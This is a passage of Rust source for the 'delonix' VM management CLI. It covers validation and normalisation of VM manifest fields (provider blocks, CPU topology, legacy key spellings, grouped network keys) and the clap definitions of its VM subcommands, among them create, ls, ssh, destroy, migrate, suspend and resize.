    let ty = p.get("type").and_then(|v| v.as_str()).or(legacy_name);
    if let Some(t) = ty {
        if !VM_PROVIDER_TYPES.contains(&t) {
            out.push(format!(
                "provider.type ('{t}' is not a provider; known: {})",
                VM_PROVIDER_TYPES.join(", ")
            ));
        }
        if let Some(flat) = spec.get("backend").and_then(|v| v.as_str()) {
            if flat != t {
                out.push(format!(
                    "provider.type ('{t}') contradicts backend: '{flat}' — say it once"
                ));
            }
        }
    }
    for (k, v) in p {
        let Some(key) = k.as_str() else { continue };
        match key {
            "type" | "name" => {}
            "spec" => match v {
                Value::Mapping(block) => {
                    let Some(t) = ty else {
                        if !block.is_empty() {
                            out.push("provider.spec (needs provider.type)".to_string());
                        }
                        continue;
                    };
                    for sub in block.keys().filter_map(|s| s.as_str()) {
                        if !vm_provider_spec_keys(t)
                            .iter()
                            .any(|(from, _)| *from == sub)
                        {
                            out.push(format!("provider.spec.{sub} (not a '{t}' VM field)"));
                        }
                    }
                }
                Value::Null => {}
                _ => out.push("provider.spec (must be a mapping)".to_string()),
            },
            vendor if VM_PROVIDER_LEGACY_VENDORS.contains(&vendor) => {
                if ty.is_some_and(|t| t != vendor) {
                    out.push(format!(
                        "provider.{vendor} (provider.name is '{}', so this block is for another hypervisor)",
                        ty.unwrap_or_default()
                    ));
                }
                if let Value::Mapping(block) = v {
                    for sub in block.keys().filter_map(|s| s.as_str()) {
                        if !VM_PROVIDER_LIBVIRT.iter().any(|(from, _)| *from == sub) {
                            out.push(format!("provider.{vendor}.{sub}"));
                        }
                    }
                }
            }
            other => out.push(format!("provider.{other}")),
        }
    }
    out.extend(topology_contradiction(spec));
    out.extend(device_problems(spec));
    out
}

/// A CPU topology that does not multiply out to the declared vCPU count is two
/// answers to one question; the generic `vcpus` is not silently overridden.
fn topology_contradiction(spec: &serde_yaml::Value) -> Option<String> {
    let flat = normalize_vm_spec(spec.clone());
    let vcpus = flat.get("vcpus")?.as_u64()?;
    let t = flat.get("cpuTopology").filter(|t| t.is_mapping())?;
    let n = |k: &str| {
        t.get(k)
            .and_then(|v| v.as_u64())
            .filter(|n| *n > 0)
            .unwrap_or(1)
    };
    let product = n("sockets") * n("cores") * n("threads");
    (product != vcpus).then(|| {
        format!(
            "provider.spec.cpuTopology ({product} CPUs) contradicts vcpus: {vcpus} — they must agree"
        )
    })
}

/// The older spellings of what now lives under `spec.provider`: the flat
/// vendor fields, the `libvirt:` group and the top-level `backend`. Still
/// accepted and lowered to the same fields; reported so a manifest moves to the
/// one canonical shape.
pub(crate) fn legacy_provider_spellings(spec: &serde_yaml::Value) -> Vec<String> {
    let serde_yaml::Value::Mapping(m) = spec else {
        return Vec::new();
    };
    const FLAT: &[&str] = &[
        "backend",
        "machine",
        "cpuModel",
        "cpu_model",
        "cpuTopology",
        "cpu_topology",
        "tpm",
        "video",
        "bootOrder",
        "boot_order",
        "extraDisks",
        "extra_disks",
        "extraNics",
        "extra_nics",
        "libvirtXmlOverlay",
        "libvirt_xml_overlay",
        "libvirtXml",
        "libvirt_xml",
        "libvirt",
    ];
    let mut out: Vec<String> = m
        .keys()
        .filter_map(|k| k.as_str())
        .filter(|k| FLAT.contains(k))
        .map(str::to_string)
        .collect();
    if let Some(serde_yaml::Value::Mapping(p)) = m.get("provider") {
        if p.contains_key("name")
            || VM_PROVIDER_LEGACY_VENDORS
                .iter()
                .any(|v| p.contains_key(*v))
        {
            out.push(
                "provider.name/provider.<vendor> (now provider.type + provider.spec)".to_string(),
            );
        }
    }
    out
}

/// Sub-keys accepted inside the grouped `network:` mapping.
const VM_NETWORK_KEYS: &[&str] = &[
    "name",
    "mode",
    "bridge",
    "staticIp",
    "allowMacSpoofing",
    "allowedSources",
    "ports",
];

/// Sub-keys inside a grouped spec that the hoist does not know — and therefore
/// throws away.
///
/// Pure, and reading the spec BEFORE `normalize_vm_spec` touches it: after the
/// hoist the group is gone (`m.remove`), which is why the top-level
/// unknown-field guard never saw these. Returns dotted paths
/// (`resources.<subkey>`) so the message points at the exact line to fix.
///
/// `network` is only a group when it is a MAPPING — in the flat form it is a
/// plain string (the network's name) and has no sub-keys to be wrong about.
pub(crate) fn unknown_group_keys(spec: &serde_yaml::Value) -> Vec<String> {
    use serde_yaml::Value;
    let Value::Mapping(m) = spec else {
        return Vec::new();
    };
    let mut out = Vec::new();
    let mut scan = |group: &str, known: &dyn Fn(&str) -> bool| {
        if let Some(Value::Mapping(g)) = m.get(group) {
            for k in g.keys().filter_map(|k| k.as_str()) {
                if !known(k) {
                    out.push(format!("{group}.{k}"));
                }
            }
        }
    };
    scan("network", &|k| VM_NETWORK_KEYS.contains(&k));
    for (group, pairs) in VM_GROUPS {
        scan(group, &|k| pairs.iter().any(|(from, _)| *from == k));
    }
    out.extend(provider_block_problems(spec));
    out
}

/// Hoists each recognized group's sub-fields to their flat top-level name.
/// Pure (no I/O) and independent of serde/`VmSpec` — testable against raw
/// YAML shapes directly. An explicit flat key always wins over a grouped one
/// of the same target name (defensive; the two shapes are not meant to be
/// mixed for the same field, but this makes the precedence unambiguous
/// rather than "whichever the map iterates last").
///
/// `network` is the one special case: the OLD flat form is a plain SCALAR
/// (`network: node1-net`), the NEW grouped form is a MAPPING (`network:
/// {name: ..., mode: ...}`) — same key, disambiguated by the YAML node's own
/// type, because `network` already existed as a flat field and reusing the
/// name (rather than inventing e.g. `net:`) is what reads naturally.
fn normalize_vm_spec(mut v: serde_yaml::Value) -> serde_yaml::Value {
    use serde_yaml::Value;
    let Value::Mapping(m) = &mut v else {
        return v;
    };

    if let Some(Value::Mapping(net)) = m.get("network").cloned() {
        m.remove("network");
        if let Some(name) = net.get("name") {
            m.insert(Value::from("network"), name.clone());
        }
        hoist(m, &net, "mode", "netMode");
        hoist(m, &net, "bridge", "bridge");
        hoist(m, &net, "staticIp", "ip");
        hoist(m, &net, "allowMacSpoofing", "allowMacSpoofing");
        hoist(m, &net, "allowedSources", "allowedSources");
        hoist(m, &net, "ports", "ports");
    }
    if let Some(Value::Mapping(p)) = m.get("provider").cloned() {
        m.remove("provider");
        let set_backend = |m: &mut serde_yaml::Mapping, ty: &str| {
            if m.get("backend").is_none_or(Value::is_null) {
                m.insert(Value::from("backend"), Value::from(ty));
            }
        };
        // Canonical: `type` + `spec`.
        if let Some(ty) = p.get("type").and_then(Value::as_str) {
            set_backend(m, ty);
            if let Some(Value::Mapping(block)) = p.get("spec") {
                for (from, to) in vm_provider_spec_keys(ty) {
                    hoist(m, block, from, to);
                }
            }
        }
        // Older spelling: `name` and/or a vendor block.
        hoist(m, &p, "name", "backend");
        for vendor in VM_PROVIDER_LEGACY_VENDORS {
            if let Some(Value::Mapping(block)) = p.get(*vendor) {
                set_backend(m, vendor);
                for (from, to) in VM_PROVIDER_LIBVIRT {
                    hoist(m, block, from, to);
                }
            }
        }
    }
    merge_device_options(m);
    for (group, pairs) in VM_GROUPS {
        if let Some(Value::Mapping(g)) = m.get(*group).cloned() {
            for (from, to) in pairs.iter() {
                hoist(m, &g, from, to);
            }
            m.remove(*group);
        }
    }
    v
}

fn hoist(m: &mut serde_yaml::Mapping, group: &serde_yaml::Mapping, from: &str, to: &str) {
    if m.contains_key(to) {
        return;
    }
    if let Some(val) = group.get(from) {
        m.insert(serde_yaml::Value::from(to), val.clone());
    }
}

fn default_vcpus() -> u32 {
    1
}
fn default_memory() -> String {
    "1G".to_string()
}
pub(crate) fn default_network() -> String {
    // The default ingress network (bridge delonix0/10.200, always present) — NOT
    // "bridge", which `resolve_net` would treat as a PRIVATE network to create
    // first (`vm create dev` failed with "ingress network 'bridge'" — the default
    // pointed at a network no one had created).
    "ingress".to_string()
}

// `Create` is bigger than the other variants (many optional VM flags) — it's a
// CLI enum parsed ONCE per invocation, not a hot-path; boxing each field just to
// please the lint would complicate the `clap` derive with no real benefit.
#[allow(clippy::large_enum_variant)]
#[derive(Subcommand)]
pub enum VmCmd {
    /// Bootstrap a project with a VM manifest.
    ///
    /// Files ALREADY FILLED IN (images included), ready to use without editing
    /// anything. For BUILDING your own qcow2 instead of running an existing
    /// one, see `vm image init` — a different job, so a different verb.
    Init {
        /// Project directory (default: the current one).
        #[arg(value_hint = clap::ValueHint::DirPath, default_value = ".")]
        dir: PathBuf,
        /// Project name (default: the directory name).
        #[arg(long)]
        name: Option<String>,
        /// Image to use. Omit = fills in with the default image.
        #[arg(long, add = ArgValueCandidates::new(super::complete::images))]
        image: Option<String>,
        /// Overwrite existing files.
        #[arg(long)]
        force: bool,
        /// Generate a complete PROJECT for a stack (e.g. `fastapi`) with best
        /// practices, instead of the generic scaffold. `--template list` shows the available ones.
        #[arg(long, short = 't', add = ArgValueCandidates::new(super::complete::templates))]
        template: Option<String>,
        /// Version parameter some templates read — an image tag, a framework
        /// version, or a toolchain version, depending on the template; the
        /// exact accepted form is documented in that template's own README.
        /// Refused with a clear error on a template that has none.
        #[arg(short = 'v', long = "template-version")]
        template_version: Option<String>,
        /// After generating, build the image, start it, and wait until healthy.
        #[arg(long)]
        up: bool,
    },
    /// Create (or auto-recover) a VM.
    Create {
        name: String,
        /// Absolute URL of a qcow2 cloud image to boot this VM from.
        ///
        /// Downloaded once and cached, so a second `create` from the same URL
        /// costs nothing. Verified against a sibling `<url>.sha256` when the
        /// publisher offers one; without it, the download is trusted on TLS
        /// alone and SAYS SO — someone pointing this at their own bucket
        /// deserves to know which of the two they got.
        #[arg(long = "url-img", conflicts_with_all = ["disk"])]
        url_img: Option<String>,
        /// Base disk (qcow2/raw) — becomes a per-VM overlay. Omit to use the
        /// local golden VM image (if there is exactly one; `vm image ls`).
        #[arg(long, add = ArgValueCandidates::new(super::complete::vm_images))]
        disk: Option<String>,
        /// Base distro of the VM (semantic selector: `ubuntu`|`debian`|`rocky`|`fedora`). Without `--disk`/`--url-img` it picks the matching official `base` image and first checks the VM image repository is reachable; with `--disk` it cross-checks the resolved image's own distro and refuses a mismatch
        #[arg(long, value_enum)]
        distro: Option<super::vmimage::Distro>,
        /// vCPUs (default: 1, or the image's `VCPUS` — see `HYPERVISOR`/`VCPUS`
        /// in `delonix vm image init` — when `--disk` names a local image).
        #[arg(long)]
        vcpus: Option<u32>,
        /// Memory (`"2G"`/`"1024M"`; default: `1G`, or the image's `MEMORY`
        /// when `--disk` names a local image).
        #[arg(long)]
        memory: Option<String>,
        /// Ingress network for the tap (default: the system ingress network; a
        /// custom network must be created first with `delonix network create`).
        #[arg(long, default_value = "ingress", add = ArgValueCandidates::new(super::complete::networks))]
        network: String,
        /// Isolation namespace (default `default`): VMs of different namespaces do not reach each other. Requires `--backend cloud-hypervisor`
        //
        // Deliberately ONE line, like every other flag in this group: clap's
        // derive turns a multi-paragraph doc comment into a `long_help`, and the
        // help translation looks the rendered string up verbatim — so a second
        // paragraph would silently come out untranslated under `--l18n=pt`.
        // The nuance (why libvirt is refused) is in the error the user actually
        // hits, in `vm_namespace_supported`, and in the release notes.
        #[arg(long, add = ArgValueCandidates::new(super::complete::namespaces))]
        namespace: Option<String>,
        /// Kernel for direct boot.
        #[arg(long)]
        kernel: Option<String>,
        #[arg(long)]
        initrd: Option<String>,
        /// Firmware, alternative to the kernel (cloud images).
        #[arg(long)]
        firmware: Option<String>,
        #[arg(long)]
        cmdline: Option<String>,
        /// Ready-made cloud-init (NoCloud) ISO — if given, takes priority over
        /// `--hostname`/`--ssh-key`/`--user-data` (those generate the ISO; this
        /// uses it directly).
        #[arg(long)]
        seed: Option<String>,
        /// Disk size for the node, in whole GiB — bare (`40`) or with a `G`/`Gi`
        /// suffix (`40G`). Omit to inherit the image's own size.
        ///
        /// This is the number a tenant's storage quota is counted against: it
        /// is PROVISIONED, not consumed (the overlay is thin and grows with
        /// use). Cannot be smaller than the base image.
        #[arg(long = "disk-size", value_parser = disk_gib_arg)]
        disk_size_gib: Option<u32>,
        /// Hotplug ceiling for vCPUs (ADR-0068 D3) — omit for no headroom
        /// (every VM without this flag stays exactly as it is today).
        /// Required, together with `--memory-max`, before `vm update` can add
        /// CPU/memory to this VM while it runs.
        #[arg(long = "vcpus-max")]
        vcpus_max: Option<u32>,
        /// Hotplug ceiling for memory (ADR-0068 D3), same syntax as
        /// `--memory` — omit for no headroom.
        #[arg(long = "memory-max")]
        memory_max: Option<String>,
        /// Hostname to apply on first boot (generates the NoCloud ISO if no
        /// explicit `--seed` is given).
        #[arg(long)]
        hostname: Option<String>,
        /// Authorized public SSH key, `ssh-ed25519 AAAA...` or `@path`
        /// to read from a file. Repeatable.
        #[arg(long = "ssh-key")]
        ssh_keys: Vec<String>,
        /// Your own cloud-init `user-data` (fully replaces the default-generated
        /// one) — full control for whoever needs it.
        #[arg(value_hint = clap::ValueHint::FilePath, long)]
        user_data: Option<PathBuf>,
        /// `no`|`on-failure`|`always`.
        #[arg(long, value_parser = super::container::parse_restart_policy)]
        restart_policy: Option<String>,
        #[arg(long)]
        hugepages: bool,
        /// Core affinity, e.g. `8-15`.
        #[arg(long)]
        cpu_affinity: Option<String>,
        /// VFIO PCI passthrough, repeatable.
        #[arg(long = "device")]
        devices: Vec<String>,
        /// `cloud-hypervisor`|`libvirt` (omit: the image's `HYPERVISOR` if
        /// `--disk` names a local one, else `DELONIX_VM_BACKEND`/`vm
        /// default-backend`/auto-detection, in that order).
        #[arg(long)]
        backend: Option<String>,
        /// Capability the backend must support on this host (a catalog name such as `vm.snapshot.memory`; repeatable; `delonix provider ls` lists them). Refused before anything is created, and auto-detection only picks a backend that has them all
        #[arg(long = "require", value_name = "CAPABILITY", add = ArgValueCandidates::new(super::complete::capabilities))]
        require: Vec<String>,
        /// libvirt only: `user`|`nat`|`bridge`.
        #[arg(long)]
        net_mode: Option<String>,
        /// Bridge name (net-mode=bridge) or libvirt network (nat).
        #[arg(long)]
        bridge: Option<String>,
        /// Static IP (libvirt nat mode): DHCP reservation on the libvirt network.
        #[arg(long)]
        ip: Option<String>,
        /// Opt this VM's NIC out of the MAC anti-spoofing, so the guest may send frames with any source MAC (a nested hypervisor's guests need it): the libvirt filter (nat/bridge), or on cloud-hypervisor the engine network's MAC pin, whose source-address check stays. Weakens isolation on the L2; the node policy must grant it (allowSourceCheckOptOut); off by default, persisted, shown by `vm describe` (ADR-0055, ADR-0121)
        #[arg(long = "allow-mac-spoofing")]
        allow_mac_spoofing: bool,
        /// cloud-hypervisor only: a source prefix this VM may send from beyond its own address — the addresses a nested hypervisor's guests use (repeatable). The node policy must grant it (allowedSourcePrefixes); persisted, shown by `vm describe` (ADR-0121)
        #[arg(long = "allow-source", value_name = "PREFIX")]
        allow_source: Vec<String>,
        /// Publish a guest port on the host: `[hostIp:]hostPort:guestPort[/tcp|udp]`, the spelling of `container run -p` (repeatable); the host IP defaults to 127.0.0.1. Recorded and shown by `vm describe`; a host port another VM, a container or a host process holds is refused (ADR-0130)
        #[arg(long = "publish", short = 'p', value_name = "SPEC")]
        publish: Vec<String>,
        /// VNC graphical console (libvirt backend only — Cloud Hypervisor has no display).
        #[arg(long)]
        vnc: bool,
        /// After starting, attach to the serial console to watch the boot live (Ctrl-D to detach).
        #[arg(long)]
        console: bool,
        /// After starting, wait (with a spinner) until the VM answers, up to --boot-timeout; if it never does, exit 124 (DX-8503) and leave the VM running.
        #[arg(long)]
        wait: bool,
        /// Seconds to wait with --wait (default 120).
        #[arg(long = "boot-timeout", default_value_t = 120)]
        boot_timeout: u64,
        /// Throwaway VM: destroy it, with all its artifacts, as soon as it is stopped
        /// (`vm stop`, or a poweroff from inside the guest) — the VM twin of `container run --rm`.
        #[arg(long = "rm")]
        rm: bool,
        /// Like `--rm`, but keep the stopped VM for this long first (`30s`, `10m`, `2h`, `1d`)
        /// so a proof of concept can be inspected or restarted before it goes.
        #[arg(long = "rm-after", value_name = "DURATION")]
        rm_after: Option<String>,
        /// Capture the serial console to a file for `delonix vm logs` (and log shippers) instead of keeping it interactive — `vm console` is then unavailable (one guest serial port).
        #[arg(long = "capture-serial")]
        capture_serial: bool,
    },
    /// VM image management — build/pull/push/ls/rm/describe/import/convert/init/ls-remote.
    ///
    /// Everything about the DISK, never a running instance — one nested
    /// group instead of flat verbs, so `vm ls`/`vm rm` never have to answer
    /// "an instance or an image?" (`image vm` retired, folded in here
    /// together with the five verbs that were already flat directly under
    /// `vm` — `build`/`convert`/`ls-remote`/`pull`/`push` — which is why
    /// those five no longer have their own `VmCmd` variant; see AGENTS.md's
    /// "image vm → vm image" section).
    Image {
        #[command(subcommand)]
        action: super::vmimage::VmImageCmd,
    },
    /// Get or set the default VM backend.
    ///
    /// Used by `vm create` when neither `--backend` nor `DELONIX_VM_BACKEND`
    /// is given. It lives in the node's providers file (`defaultProvider`,
    /// ADR-0054): `--set` edits that line and nothing else in the file. With
    /// no flag, prints the current default (`none` if auto-detection decides).
    DefaultBackend {
        /// Set `defaultProvider` in the providers file (`libvirt`, `cloud-hypervisor`, or a configured `proxmox`).
        #[arg(long)]
        set: Option<String>,
        /// Remove `defaultProvider` from the providers file.
        #[arg(long)]
        clear: bool,
    },
    /// List the VMs.
    Ls {
        /// Also probe a short list of well-known ports (22, 6443, 10250, 80,
        /// 443) on each VM's IP and show which respond — a real TCP connect
        /// per port, short timeout, run concurrently. Off by default: unlike
        /// the rest of `ls` (local state only), this does live network I/O
        /// and can add latency, especially for an unreachable/booting VM.
        #[arg(long)]
        ports: bool,
        /// Output format: `table` (default) or `json` (ADR-0005). The
        /// `ports_open` field is included only with `--ports` (same as the table
        /// column — the probe does live network I/O, off by default).
        #[arg(short = 'o', long = "output", value_enum, default_value_t)]
        output: super::output::OutputFormat,
        /// Also list the VMs that are not up (stopped or crashed).
        ///
        /// Without it `ls` shows what is UP — running or paused — the same cut
        /// `docker ps` makes. `-a` is accepted too, for `docker ps -a` parity.
        #[arg(short = 'A', short_alias = 'a', long)]
        all: bool,
        /// Print only the VM names, one per line (to compose with `rm`/`stop`) —
        /// the VM analogue of `container ls -q`. Ignored with `-o json`.
        #[arg(short = 'q', long)]
        quiet: bool,
        /// Show only the VMs of this isolation namespace (see `vm create
        /// --namespace`). Omit to list every namespace.
        ///
        /// Filtering is the only way to read a namespace off this listing on a
        /// host that uses none: the NAMESPACE column hides itself when every
        /// row would say `default`. Passing the flag prints the value verbatim
        /// instead, so the filter is visible in its own output.
        #[arg(long)]
        namespace: Option<String>,
        /// Add USER and PASSWORD: each VM's login (ADR-0048) — declared with
        /// `credentials:`, the documented default of an appliance image this
        /// repository builds, or `-`. The password shows where it lives
        /// (`(secret NAME)`), not its value.
        #[arg(long)]
        credentials: bool,
        /// With `--credentials`: print the password itself.
        #[arg(long, requires = "credentials")]
        reveal: bool,
    },
    /// Attach to the VM's serial console (interactive terminal).
    ///
    /// Works with no IP (boot logs, login). Escape: Ctrl-D .
    Console {
        #[arg(add = ArgValueCandidates::new(super::complete::vms))]
        name: String,
        /// Key that detaches the console, as `^X` (default `^D`). Also settable via `$DELONIX_CONSOLE_ESCAPE`.
        #[arg(short = 'e', long = "escape")]
        escape: Option<String>,
    },
    /// Read the VM's captured serial console — boot/kernel/systemd/app output.
    ///
    /// Needs the VM created with `--capture-serial` (the file a log shipper
    /// tails). Mirrors `container logs`: non-interactive, follows on `-f`.
    Logs {
        #[arg(add = ArgValueCandidates::new(super::complete::vms))]
        name: String,
        /// Follow the serial log as new lines arrive (Ctrl-C to stop).
        #[arg(short = 'f', long = "follow")]
        follow: bool,
        /// Print only the last N lines of the existing log first.
        #[arg(long = "tail", value_name = "N")]
        tail: Option<usize>,
    },
    /// SSH into a VM by NAME, or straight to an address.
    ///
    /// The name is enough — its IP comes from the record. With a trailing
    /// command, runs it and returns instead of opening a shell.
    ///
    /// `delonix vm ssh dev` · `delonix vm ssh dev -- systemctl status` ·
    /// `delonix vm ssh 192.168.122.50 -l root`
    Ssh {
        /// VM name (`vm ls`) or an IP/hostname to go to directly.
        #[arg(add = ArgValueCandidates::new(super::complete::vms))]
        target: String,
        /// Login user. Default: `delonix` on cloud-init images, `root` on appliances (which have no `delonix` account).
        #[arg(short = 'l', long = "user")]
        user: Option<String>,
        /// Private key to authenticate with (`ssh -i`).
        #[arg(value_hint = clap::ValueHint::FilePath, short = 'i', long = "identity")]
        identity: Option<PathBuf>,
        /// Command to run instead of an interactive shell.
        #[arg(trailing_var_arg = true)]
        command: Vec<String>,
    },
    /// Print the VNC address of a graphical VM (created with `--vnc`, libvirt).
    Vnc {
        #[arg(add = ArgValueCandidates::new(super::complete::vms))]
        name: String,
    },
    /// Which published ports a VM can actually reach, and how to fix the rest.
    ///
    /// A port published to the default `127.0.0.1` is invisible to a VM —
    /// this lists the libvirt gateways, reads each port's LIVE bind, and for
    /// every loopback-only one prints the exact republish command.
    Reach,
    /// EXPERIMENTAL (root): give a libvirt VM DIRECT IP reachability to a
    /// container SDN network.
    ///
    /// A veth from the host into the holder netns, plus routes. Defaults to a
    /// DRY-RUN; add `--apply` (as root) to establish it.
    Bridge {
        #[arg(add = ArgValueCandidates::new(super::complete::networks))]
        network: String,
        /// VM subnet(s) to route back (default: auto-detected `virbr*`). Repeatable.
        #[arg(long = "vm-subnet")]
        vm_subnet: Vec<String>,
        /// Actually run the privileged plan (requires root). Without it: dry-run.
        #[arg(long)]
        apply: bool,
    },
    /// Tear down a `vm bridge` (dry-run without `--apply`).
    ///
    /// Removes the subnets `vm bridge --apply` recorded. A bridge made before
    /// that record existed falls back to the auto-detected `virbr*`.
    Unbridge {
        #[arg(add = ArgValueCandidates::new(super::complete::networks))]
        network: String,
        /// VM subnet(s) to close as well (default: the ones `vm bridge` recorded). Repeatable.
        #[arg(long = "vm-subnet")]
        vm_subnet: Vec<String>,
        /// Actually run the privileged teardown (requires root). Without it: dry-run.
        #[arg(long)]
        apply: bool,
    },
    /// Destroy VMs and everything they own — provider-side VM, disks, snapshots.
    ///
    /// Unlike `stop` this is not reversible. It goes through the VM's own
    /// backend (libvirt, Proxmox, Cloud Hypervisor) and removes the overlay,
    /// seed, snapshots, sockets, logs, extra disks and the DHCP reservation.
    /// If the provider refuses, the record is kept and the error says why —
    /// `--force` drops the local state anyway. Shared volumes are never
    /// deleted; extra disks outside the state directory only with
    /// `--purge-disks`.
    #[command(alias = "rm")]
    Destroy {
        #[arg(required = true, num_args = 1.., add = ArgValueCandidates::new(super::complete::vms))]
        names: Vec<String>,
        /// Delete the local state even if the provider refuses the removal.
        #[arg(short = 'f', long)]
        force: bool,
        /// Also delete extra disks that live outside the state directory.
        #[arg(long)]
        purge_disks: bool,
        /// Skip a VM that is running again (used by the `--rm-after` timer, so a
        /// VM restarted during its grace period is not destroyed under you).
        #[arg(long, hide = true)]
        if_stopped: bool,
    },
    /// Stop the VM (preserves disk, record and snapshots).
    ///
    /// The guest is asked to shut down, as its power button would, and has
    /// `--time` seconds for it. After that its power is cut, and the command says so.
    #[command(alias = "down")]
    Stop {
        #[arg(add = ArgValueCandidates::new(super::complete::vms))]
        name: String,
        /// Seconds the guest has to shut down before its power is cut (0 = cut it now).
        #[arg(short = 't', long, default_value_t = delonix_vm::DEFAULT_STOP_GRACE.as_secs(),
              value_parser = clap::value_parser!(u64).range(0..=delonix_vm::MAX_STOP_GRACE.as_secs()))]
        time: u64,
    },
    /// Start an existing, stopped VM — idempotent (already running = no-op).
    ///
    /// A suspended VM continues from its saved memory instead of booting.
    ///
    /// Reboots with everything recorded at its last `create`/`start` — base
    /// disk/vcpus/memory/network/backend AND the boot shape (custom
    /// kernel/seed/volumes/static IP/VNC/TPM/CPU topology/extra disks and
    /// NICs/advanced libvirt knobs) — reusing the same overlay, so disk state
    /// is preserved. A VM created before the engine persisted that shape has
    /// none recorded; re-run its original `vm create` (idempotent) once to
    /// stamp it.
    Start {
        #[arg(add = ArgValueCandidates::new(super::complete::vms))]
        name: String,
        /// After starting, wait (with a spinner) until the VM answers, up to --boot-timeout; if it never does, exit 124 (DX-8503) and leave the VM running.
        #[arg(long)]
        wait: bool,
        /// Seconds to wait with --wait (default 120).
        #[arg(long = "boot-timeout", default_value_t = 120)]
        boot_timeout: u64,
    },
    /// Stop (if running) then start — always a real reboot, unlike `start`.
    /// Same recovered-fields limits as `start`.
    Restart {
        #[arg(add = ArgValueCandidates::new(super::complete::vms))]
        name: String,
        /// After starting, wait (with a spinner) until the VM answers, up to --boot-timeout; if it never does, exit 124 (DX-8503) and leave the VM running.
        #[arg(long)]
        wait: bool,
        /// Seconds to wait with --wait (default 120).
        #[arg(long = "boot-timeout", default_value_t = 120)]
        boot_timeout: u64,
        /// Seconds the guest has to shut down before its power is cut (0 = cut it now).
        #[arg(short = 't', long, default_value_t = delonix_vm::DEFAULT_STOP_GRACE.as_secs(),
              value_parser = clap::value_parser!(u64).range(0..=delonix_vm::MAX_STOP_GRACE.as_secs()))]
        time: u64,
    },
    /// Clone a VM into a new, independent one — its own disk, MAC and UUID (libvirt).
    Clone {
        #[arg(add = ArgValueCandidates::new(super::complete::vms))]
        source: String,
        name: String,
        /// After starting, wait (with a spinner) until the VM answers, up to --boot-timeout; if it never does, exit 124 (DX-8503) and leave the VM running.
        #[arg(long)]
        wait: bool,
        /// Seconds to wait with --wait (default 120).
        #[arg(long = "boot-timeout", default_value_t = 120)]
        boot_timeout: u64,
    },
    /// Mark a VM as a template: a frozen base for `vm clone`, which does not boot (libvirt).
    Template {
        #[arg(add = ArgValueCandidates::new(super::complete::vms))]
        name: String,
    },
    /// Move a VM to another `delonix` host — real downtime, no shared storage.
    ///
    /// Stops the VM (if running), flattens its overlay to a standalone qcow2,
    /// transfers it over SSH, registers it as a VM image on the target
    /// (`vm image import --appliance` — the disk already carries its own
    /// configured state, a fresh cloud-init pass would be wrong there), and
    /// creates the VM from it. True live migration (near-zero downtime) is
    /// out of scope: Cloud Hypervisor has no disk-migration primitive, and
    /// even libvirt/QEMU's NBD-based path would need network reachability and
    /// convergence handling this engine does not have.
    Migrate {
        #[arg(add = ArgValueCandidates::new(super::complete::vms))]
        name: String,
        /// Target host (address or hostname the SSH client resolves).
        #[arg(long)]
        host: String,
        /// SSH user on the target (default: `delonix`, the account the golden image creates).
        #[arg(long, default_value = "delonix")]
        user: String,
        /// SSH private key for the target.
        #[arg(long = "ssh-key", value_hint = clap::ValueHint::FilePath)]
        ssh_key: Option<PathBuf>,
        /// SSH port on the target (default: 22).
        #[arg(long = "ssh-port")]
        ssh_port: Option<u16>,
        /// Network on the TARGET host for the recreated VM — a network name is local to a host, never inherited from the source.
        #[arg(long)]
        network: String,
        /// Backend on the target (default: its own auto-detection/preference).
        #[arg(long)]
        backend: Option<String>,
        /// vCPUs on the target (default: the source VM's current value).
        #[arg(long)]
        vcpus: Option<u32>,
        /// Memory on the target (default: the source VM's current value).
        #[arg(long)]
        memory: Option<String>,
        /// Remove the source VM once the target confirms it was created.
        #[arg(long = "remove-source")]
        remove_source: bool,
    },
    /// Suspend a running VM's vCPUs — guest memory stays intact, unlike `stop`.
    ///
    /// The same notion as `container pause` (cgroup freezer), not `vm
    /// snapshot` (which persists a checkpoint to disk and survives a reboot
    /// of the host; this does not — the VMM process keeps the memory in
    /// RAM). Resume with `unpause`. Refuses a VM that is not currently
    /// running.
    Pause {
        #[arg(add = ArgValueCandidates::new(super::complete::vms))]
        name: String,
    },
    /// Resume a VM suspended with `pause`. Refuses a VM that is not paused.
    Unpause {
        #[arg(add = ArgValueCandidates::new(super::complete::vms))]
        name: String,
    },
    /// Save a running VM's memory to disk and give its RAM and CPU back to the host.
    ///
    /// `vm start` continues the guest from the same instant: its programs are
    /// still running. Unlike `pause` it holds no memory meanwhile, and unlike
    /// `stop` nothing is lost. Until then its disk, size and devices cannot
    /// change. `vm stop` leaves it suspended; `vm restart` discards the saved
    /// memory and boots. The memory is written unencrypted where libvirt keeps
    /// its state, readable by its administrator only.
    ///
    /// libvirt backend. A VM with a passed-through device (`--device`), or whose
    /// guest has a shared host directory (`--volume`) mounted, cannot be suspended.
    Suspend {
        #[arg(add = ArgValueCandidates::new(super::complete::vms))]
        name: String,
    },
    /// Change a STOPPED VM's cloud-init — hostname, user, SSH keys — for its next boot.
    ///
    /// Refused while the VM runs or is paused: the guest reads cloud-init at
    /// boot. `--ssh-key` REPLACES the keys the VM had; a flag not given keeps
    /// its value. On Proxmox the node's config is changed, the cloud-init drive
    /// regenerated, and the node's own rendering read back. The local backends
    /// refuse it: their seed is an ISO built at create, and a guest only re-runs
    /// cloud-init for a new instance id. An appliance image is refused.
    #[command(name = "cloud-init")]
    CloudInit {
        #[arg(add = ArgValueCandidates::new(super::complete::vms))]
        name: String,
        /// New guest hostname (a DNS label).
        #[arg(long)]
        hostname: Option<String>,
        /// Account the keys land on.
        #[arg(long)]
        user: Option<String>,
        /// Authorized public SSH key, `ssh-ed25519 AAAA...` or `@path` to read
        /// from a file. Repeatable; replaces the VM's keys.
        #[arg(long = "ssh-key")]
        ssh_keys: Vec<String>,
    },
    /// Change a STOPPED VM's vCPUs, memory and/or boot disk size for its
    /// next boot.
    ///
    /// A cold resize: refused while the VM is running or paused, because a
    /// guest that only sees the change after its next reboot has not been
    /// resized yet. On libvirt and Cloud Hypervisor the record is the whole
    /// definition and `vm start` rebuilds the VM from it; on Proxmox the node's
    /// config is changed and read back, and the node is asked too — a VM
    /// started from its own UI is refused even if the record says stopped.
    /// A value that does not parse (`2GB`) is refused, never read as a default.
    ///
    /// `--disk-size` only GROWS the boot disk, never shrinks it — there is
    /// no flag for that. Most guests pick up the new space on their own next
    /// boot (the golden images' own cloud-init already runs `growpart`); a
    /// guest without that needs its own `growpart`/`resize2fs` by hand.
    Resize {
        #[arg(add = ArgValueCandidates::new(super::complete::vms))]
        name: String,
        /// New number of vCPUs (at least 1).
        #[arg(long)]
        vcpus: Option<u32>,
        /// New memory: a number with an optional M/G suffix (`768M`, `4G`, `4Gi`).
